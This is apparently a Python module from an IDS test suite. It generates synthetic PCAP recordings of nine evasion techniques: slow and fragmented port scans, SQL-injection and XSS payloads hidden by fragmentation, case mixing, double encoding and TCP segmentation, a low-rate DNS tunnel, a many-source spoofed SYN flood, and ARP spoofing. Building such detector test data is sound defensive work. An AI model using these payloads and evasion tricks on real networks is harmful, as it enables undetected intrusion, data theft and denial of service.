"""Phase 3: synthetic EVASION recordings.

An "evasion" is a trick an attacker uses so that an IDS does not notice an
attack, while the attack still works against the victim. Each function below
adds one such trick on top of normal background traffic.

Like the rest of pcapgen, nothing is ever sent on a network: the packets only
go into PCAP files. All addresses are private, all MACs are fake.

Usage:   python -m pcapgen.evasion                 (writes data/pcaps/evasion/
                                                    and data/ground_truth_evasion.json)
         python -m pcapgen.evasion --out some/dir
"""
import argparse
import json
from pathlib import Path
from urllib.parse import quote

from scapy.layers.inet import IP, TCP, fragment
from scapy.layers.l2 import Ether
from scapy.packet import Raw

from layerguard.layers import ARP_SPOOF, DNS_TUNNEL, PORT_SCAN, SYN_FLOOD, WEB_ATTACK

from . import hosts
from .__main__ import T0, iso
from .attacks import truth
from .hosts import CLIENTS, ROUTER, SERVER, link_macs
from .normal import HTTP_OK, add_normal_traffic
from .traffic import Traffic


# ---------------------------------------------------------------------------
# small helpers
# ---------------------------------------------------------------------------
def add_fragmented(tr, src, dst, layer4, t, fragsize):
    """Build Ether/IP/layer4, cut the IP packet into fragments of `fragsize`
    bytes of payload (a multiple of 8, as IP requires) and add every fragment.
    This is what `nmap -f` and the tool `fragroute` do."""
    src_mac, dst_mac = link_macs(src, dst)
    whole = IP(src=src.ip, dst=dst.ip, id=tr.rng.randint(1, 65535)) / layer4
    for k, frag in enumerate(fragment(whole, fragsize=fragsize)):
        tr.add(Ether(src=src_mac, dst=dst_mac) / frag, t + 0.0001 * k)


def http_session_custom(tr, client, server, dport, t, request: bytes, response: bytes,
                        segment_size=None, fragsize=None, rtt=0.002):
    """A complete TCP conversation that sends one HTTP request in an unusual way.

    segment_size: cut the request into TCP segments of this many bytes
                  (each one ACKed by the server). The pattern then only exists
                  when the segments are glued back together ("reassembled").
    fragsize:     send the request in ONE TCP segment, but cut the IP packet
                  into IP fragments with this much payload each.
    """
    sport = tr.ephemeral_port()
    c_seq = tr.rng.randint(0, 2**31)
    s_seq = tr.rng.randint(0, 2**31)
    half = rtt / 2
    tr.ip_packet(client, server, TCP(sport=sport, dport=dport, flags="S", seq=c_seq), t)
    t += half
    c_seq += 1
    tr.ip_packet(server, client, TCP(sport=dport, dport=sport, flags="SA", seq=s_seq,
                                     ack=c_seq), t)
    t += half
    s_seq += 1
    tr.ip_packet(client, server, TCP(sport=sport, dport=dport, flags="A", seq=c_seq,
                                     ack=s_seq), t)
    t += half
    if fragsize:
        seg = TCP(sport=sport, dport=dport, flags="PA", seq=c_seq, ack=s_seq) / Raw(request)
        add_fragmented(tr, client, server, seg, t, fragsize)
        c_seq += len(request)
        t += half
        tr.ip_packet(server, client, TCP(sport=dport, dport=sport, flags="A", seq=s_seq,
                                         ack=c_seq), t)
        t += half
    else:
        size = segment_size or len(request)
        for i in range(0, len(request), size):
            piece = request[i:i + size]
            tr.ip_packet(client, server, TCP(sport=sport, dport=dport, flags="PA",
                                             seq=c_seq, ack=s_seq) / Raw(piece), t)
            c_seq += len(piece)
            t += half
            tr.ip_packet(server, client, TCP(sport=dport, dport=sport, flags="A",
                                             seq=s_seq, ack=c_seq), t)
            t += half
    tr.ip_packet(server, client, TCP(sport=dport, dport=sport, flags="PA", seq=s_seq,
                                     ack=c_seq) / Raw(response), t)
    s_seq += len(response)
    t += half
    tr.ip_packet(client, server, TCP(sport=sport, dport=dport, flags="A", seq=c_seq,
                                     ack=s_seq), t)
    t += half
    for a, b, flags in ((client, server, "FA"), (server, client, "FA")):
        if a is client:
            tr.ip_packet(a, b, TCP(sport=sport, dport=dport, flags=flags, seq=c_seq,
                                   ack=s_seq), t)
            c_seq += 1
        else:
            tr.ip_packet(a, b, TCP(sport=dport, dport=sport, flags=flags, seq=s_seq,
                                   ack=c_seq), t)
            s_seq += 1
        t += half
    tr.ip_packet(client, server, TCP(sport=sport, dport=dport, flags="A", seq=c_seq,
                                     ack=s_seq), t)
    return t + half


def get_request(path: str) -> bytes:
    return (f"GET {path} HTTP/1.1\r\nHost: server.lan\r\n"
            f"User-Agent: evasion-test\r\n\r\n").encode()


def web_attack_truth(attacker, start, end, description, evasion, requests):
    return truth(WEB_ATTACK, attacker, f"{SERVER.ip}:80", start, end, description,
                 evasion=evasion, requests=requests)


# ---------------------------------------------------------------------------
# E1  slow port scan
# ---------------------------------------------------------------------------
def slow_port_scan(tr, start):
    """Like `nmap -T0/-T1 --scan-delay 12s`: a SYN scan of 40 common ports, ONE
    probe every 12 seconds (8 minutes in total). Any 10-second window contains
    at most one probe, far below "more than 15 ports in 10 s"."""
    scanner, target = hosts.SCANNER, SERVER
    open_ports = {22, 80, 443}
    ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995,
             1433, 1521, 1723, 2049, 3306, 3389, 5432, 5900, 5985, 6379, 8000, 8080,
             8443, 8888, 9000, 9090, 9200, 10000, 11211, 27017, 50000, 161, 389, 636, 873]
    sport = tr.ephemeral_port()
    t = start
    for port in ports:
        tr.syn_only(scanner, target, sport, port, t)
        if port in open_ports:
            tr.ip_packet(target, scanner, TCP(sport=port, dport=sport, flags="SA"), t + 0.0004)
            tr.ip_packet(scanner, target, TCP(sport=sport, dport=port, flags="R"), t + 0.0008)
        else:
            tr.ip_packet(target, scanner, TCP(sport=port, dport=sport, flags="RA"), t + 0.0004)
        last = t
        t += 12.0
    return [truth(PORT_SCAN, scanner, target.ip, start, last,
                  f"slow SYN scan: {len(ports)} ports, one every 12 s",
                  evasion="slow scan (below the time-window threshold)",
                  ports_scanned=len(ports))]


# ---------------------------------------------------------------------------
# E2  fragmented port scan
# ---------------------------------------------------------------------------
def fragmented_port_scan(tr, start):
    """Like `nmap -f`: a fast SYN scan of ports 1-200, but every SYN is cut into
    IP fragments carrying only 8 bytes each. The TCP header (20 bytes) is spread
    over 3 fragments, so the flags and even the ports are not in one packet.
    The target reassembles the fragments and answers normally."""
    scanner, target = hosts.SCANNER, SERVER
    open_ports = {22, 80, 443}
    sport = tr.ephemeral_port()
    t = start
    for port in range(1, 201):
        add_fragmented(tr, scanner, target,
                       TCP(sport=sport, dport=port, flags="S", seq=tr.rng.randint(0, 2**31)),
                       t, fragsize=8)
        if port in open_ports:
            tr.ip_packet(target, scanner, TCP(sport=port, dport=sport, flags="SA"), t + 0.0006)
            add_fragmented(tr, scanner, target, TCP(sport=sport, dport=port, flags="R"),
                           t + 0.0009, fragsize=8)
        else:
            tr.ip_packet(target, scanner, TCP(sport=port, dport=sport, flags="RA"), t + 0.0006)
        t += 0.01
    return [truth(PORT_SCAN, scanner, target.ip, start, t,
                  "SYN scan of ports 1-200, every SYN in 8-byte IP fragments (nmap -f)",
                  evasion="IP fragmentation", ports_scanned=200)]


# ---------------------------------------------------------------------------
# E3 - E6  web attack evasions
# ---------------------------------------------------------------------------
BASE_ATTACKS = [
    "1' OR 1=1--",
    "1' UNION SELECT username, password FROM users--",
    "<script>alert(document.cookie)</script>",
    "<img src=x onerror=alert(1)>",
]


def fragmented_web_attack(tr, start):
    """The usual URL-encoded attack requests, but each request's IP packet is cut
    into IP fragments of 24 bytes of payload, so the attack text is split over
    several fragments (like the tool fragroute)."""
    attacker = hosts.WEB_ATTACKER
    paths = ["/products?id=" + quote(BASE_ATTACKS[0]), "/products?id=" + quote(BASE_ATTACKS[1]),
             "/search?q=" + quote(BASE_ATTACKS[2]), "/profile?name=" + quote(BASE_ATTACKS[3])]
    t = start
    for path in paths:
        end = http_session_custom(tr, attacker, SERVER, 80, t, get_request(path), HTTP_OK,
                                  fragsize=24)
        t += 3.0
    return [web_attack_truth(attacker, start, end,
                             f"{len(paths)} SQLi/XSS requests, each in 24-byte IP fragments",
                             "IP fragmentation", len(paths))]


def mixed_case_web_attack(tr, start):
    """SQLi/XSS written in MiXeD cAsE and fully URL-encoded (every character of
    the attack is written as %XX), e.g. <ScRiPt> -> %3C%53%63%52%69%50%74%3E.
    Databases and browsers ignore the case, so the attack still works."""
    attacker = hosts.WEB_ATTACKER

    def encode_all(text):       # %XX for every character, even letters
        return "".join(f"%{ord(c):02X}" for c in text)

    payloads = ["1' oR 1=1--", "1' UnIoN SeLeCt username, password FROM users--",
                "<ScRiPt>alert(document.cookie)</sCrIpT>", "<IMG SRC=x OnErRoR=alert(1)>",
                "JaVaScRiPt:alert(1)"]
    paths = ["/products?id=" + encode_all(payloads[0]), "/products?id=" + encode_all(payloads[1]),
             "/search?q=" + encode_all(payloads[2]), "/profile?name=" + quote(payloads[3]),
             "/redirect?url=" + quote(payloads[4])]
    t = start
    for path in paths:
        end = http_session_custom(tr, attacker, SERVER, 80, t, get_request(path), HTTP_OK)
        t += 3.0
    return [web_attack_truth(attacker, start, end,
                             f"{len(paths)} SQLi/XSS requests in mixed case, URL-encoded",
                             "mixed case + URL encoding", len(paths))]


def double_encoded_web_attack(tr, start):
    """SQLi/XSS URL-encoded TWICE: '<' -> '%3C' -> '%253C'. Decoding once gives
    '%3C...', not '<'. This only works against web applications that decode the
    input twice (a real class of bugs), but it shows how many times each IDS decodes."""
    attacker = hosts.WEB_ATTACKER
    paths = ["/products?id=" + quote(quote(BASE_ATTACKS[0], safe=""), safe=""),
             "/products?id=" + quote(quote(BASE_ATTACKS[1], safe=""), safe=""),
             "/search?q=" + quote(quote(BASE_ATTACKS[2], safe=""), safe=""),
             "/profile?name=" + quote(quote(BASE_ATTACKS[3], safe=""), safe="")]
    t = start
    for path in paths:
        end = http_session_custom(tr, attacker, SERVER, 80, t, get_request(path), HTTP_OK)
        t += 3.0
    return [web_attack_truth(attacker, start, end,
                             f"{len(paths)} SQLi/XSS requests, URL-encoded twice",
                             "double URL encoding", len(paths))]


def split_segment_web_attack(tr, start):
    """The usual attack requests, but each request is cut into TCP segments of
    only 8 bytes. No single packet contains a whole pattern (or even the whole
    'GET ... HTTP/1.1' line). The web server glues the segments back together."""
    attacker = hosts.WEB_ATTACKER
    paths = ["/products?id=" + quote(BASE_ATTACKS[0]), "/products?id=" + quote(BASE_ATTACKS[1]),
             "/search?q=" + quote(BASE_ATTACKS[2]), "/profile?name=" + quote(BASE_ATTACKS[3])]
    t = start
    for path in paths:
        end = http_session_custom(tr, attacker, SERVER, 80, t, get_request(path), HTTP_OK,
                                  segment_size=8)
        t += 3.0
    return [web_attack_truth(attacker, start, end,
                             f"{len(paths)} SQLi/XSS requests, each split into 8-byte TCP segments",
                             "TCP segmentation", len(paths))]


# ---------------------------------------------------------------------------
# E7  low-and-slow DNS tunnel
# ---------------------------------------------------------------------------
def low_slow_dns_tunnel(tr, start):
    """A patient DNS tunnel: 50 queries in 10 minutes (one every 12 s, so 5 per
    minute), and each name carries only 2 labels of 20 and 18 random characters
    (about 60 characters in total). Every name is shorter than 100, every label
    shorter than 30 (so the entropy check is not even applied), and 5 queries
    per minute is far below 100. Data still leaks out, just slowly."""
    tunneler, dns_server = hosts.DNS_TUNNELER, ROUTER
    alphabet = "abcdefghijklmnopqrstuvwxyz234567"
    t = start
    for _ in range(50):
        d1 = "".join(tr.rng.choice(alphabet) for _ in range(20))
        d2 = "".join(tr.rng.choice(alphabet) for _ in range(18))
        tr.dns_lookup(tunneler, dns_server, f"{d1}.{d2}.t.tunnel.example.test", "10.10.0.200", t)
        last = t
        t += 12.0
    return [truth(DNS_TUNNEL, tunneler, dns_server.ip, start, last,
                  "50 DNS queries with ~60-character random names, 5 per minute",
                  evasion="low and slow (short names, low rate)", queries=50)]


# ---------------------------------------------------------------------------
# E8  SYN flood from very many sources
# ---------------------------------------------------------------------------
def many_source_syn_flood(tr, start):
    """1200 SYNs in 5 s to the web server's port 80 from 400 forged sources,
    only 3 SYNs each. Any rule that counts per SOURCE sees just 3 packets."""
    target, dport = SERVER, 80
    senders = set()
    while len(senders) < 400:
        senders.add(f"{hosts.SPOOFED_PREFIX}{tr.rng.randint(0, 255)}.{tr.rng.randint(1, 254)}")
    plan = [ip for ip in sorted(senders) for _ in range(3)]
    tr.rng.shuffle(plan)
    t = start
    for src_ip in plan:
        sport = tr.ephemeral_port()
        tr.add(Ether(src=ROUTER.mac, dst=target.mac) / IP(src=src_ip, dst=target.ip) /
               TCP(sport=sport, dport=dport, flags="S", seq=tr.rng.randint(0, 2**31)), t)
        tr.add(Ether(src=target.mac, dst=ROUTER.mac) / IP(src=target.ip, dst=src_ip) /
               TCP(sport=dport, dport=sport, flags="SA"), t + 0.0003)
        t += 5.0 / len(plan)
    return [truth(SYN_FLOOD, None, f"{target.ip}:{dport}", start, t,
                  f"SYN flood: {len(plan)} SYNs from {len(senders)} forged sources (3 each) in 5 s",
                  seen_as="unknown", evasion="many sources, each below a per-source limit",
                  syn_count=len(plan), sources=len(senders))]


# ---------------------------------------------------------------------------
# E9  ARP spoof that starts before the real owner speaks
# ---------------------------------------------------------------------------
def arp_spoof_attacker_first(tr, start):
    """The same ARP poisoning as arp_spoof.pcap, but it is already running when
    the recording (= the IDS) starts: the attacker's lie "192.168.1.1 is at
    de:ad:be:ef:00:66" is the FIRST thing ever said about 192.168.1.1. The real
    router only answers a moment later. This happens when an IDS is started or
    restarted in the middle of an attack."""
    attacker, victim = hosts.ARP_ATTACKER, CLIENTS[0]
    times = [start + 2 * i for i in range(16)]
    for t in times:
        tr.arp_reply(attacker.mac, ROUTER.ip, victim, t)
    return [truth(ARP_SPOOF, attacker, ROUTER.ip, times[0], times[-1],
                  f"{attacker.mac} claims to be the router {ROUTER.ip}, starting before "
                  f"the router's first ARP message",
                  evasion="attack already running when the IDS starts",
                  real_mac=ROUTER.mac)]


# file name: (seed, background seconds, attack function, attack start offset, short title)
EVASION_PLANS = {
    "e1_slow_port_scan.pcap":       (21, 520, slow_port_scan, 15, "Slow port scan"),
    "e2_frag_port_scan.pcap":       (22, 90, fragmented_port_scan, 15, "Fragmented port scan"),
    "e3_frag_web_attack.pcap":      (23, 90, fragmented_web_attack, 15, "Web attack in IP fragments"),
    "e4_mixed_case_web.pcap":       (24, 90, mixed_case_web_attack, 15, "Web attack, mixed case + encoding"),
    "e5_double_encoded_web.pcap":   (25, 90, double_encoded_web_attack, 15, "Web attack, double URL-encoded"),
    "e6_split_segment_web.pcap":    (26, 90, split_segment_web_attack, 15, "Web attack in 8-byte TCP segments"),
    "e7_low_slow_dns_tunnel.pcap":  (27, 640, low_slow_dns_tunnel, 15, "Low-and-slow DNS tunnel"),
    "e8_many_source_syn_flood.pcap": (28, 90, many_source_syn_flood, 15, "SYN flood, 400 sources x 3"),
    # starts 0.001 s after the recording, before the router's first ARP (at +0.0105 s)
    "e9_arp_spoof_attacker_first.pcap": (29, 90, arp_spoof_attacker_first, 0.001,
                                         "ARP spoof already running at IDS start"),
}


def build_evasion(out_dir: Path) -> dict:
    pcap_dir = out_dir / "pcaps" / "evasion"
    pcap_dir.mkdir(parents=True, exist_ok=True)
    ground_truth = {}
    for name, (seed, seconds, attack_fn, offset, title) in EVASION_PLANS.items():
        tr = Traffic(seed)
        add_normal_traffic(tr, T0, seconds)
        entries = attack_fn(tr, T0 + offset)
        for e in entries:
            e["start_iso"], e["end_iso"] = iso(e["start"]), iso(e["end"])
        count = tr.save(pcap_dir / name)
        ground_truth[name] = {"title": title, "packets": count, "attacks": entries}
        print(f"  wrote {pcap_dir / name}  ({count} packets)")
    with open(out_dir / "ground_truth_evasion.json", "w") as f:
        json.dump(ground_truth, f, indent=2)
    print(f"  wrote {out_dir / 'ground_truth_evasion.json'}")
    return ground_truth


def main():
    parser = argparse.ArgumentParser(description="Generate the Phase 3 evasion PCAPs.")
    parser.add_argument("--out", default="data", help="output folder (default: data)")
    args = parser.parse_args()
    print("Generating synthetic EVASION PCAPs (fake traffic, never sent on a network)...")
    build_evasion(Path(args.out))


if __name__ == "__main__":
    main()
